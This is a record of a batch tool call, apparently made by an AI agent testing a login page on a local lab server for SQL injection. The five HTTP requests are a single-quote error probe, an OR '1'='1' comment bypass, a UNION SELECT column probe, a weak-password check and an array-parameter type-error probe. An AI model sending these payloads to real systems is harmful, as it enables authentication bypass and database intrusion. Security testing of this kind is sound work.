# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_quote_only","params":{"body":"username=%27\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":3000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"单引号诱导 SQL 错误","tool_name":"do_http_request"},{"identifier":"login_or_hash","params":{"body":"username=admin%27+OR+%271%27%3D%271%27%23\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":3000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"MySQL # 注释绕过","tool_name":"do_http_request"},{"identifier":"login_union","params":{"body":"username=admin%27+UNION+SELECT+1%2C2%2C3%23\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":3000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"UNION 注入探测列数/错误","tool_name":"do_http_request"},{"identifier":"login_phase2","params":{"body":"username=admin\u0026password=password","content-type":"application/x-www-form-urlencoded","max-body-size":3000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"常见弱口令 admin/password 对照","tool_name":"do_http_request"},{"identifier":"login_array_param","params":{"body":"username%5B%5D=admin\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":3000,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"数组参数触发类型错误","tool_name":"do_http_request"}],"identifier":"login_sql_diagnostics"}
```

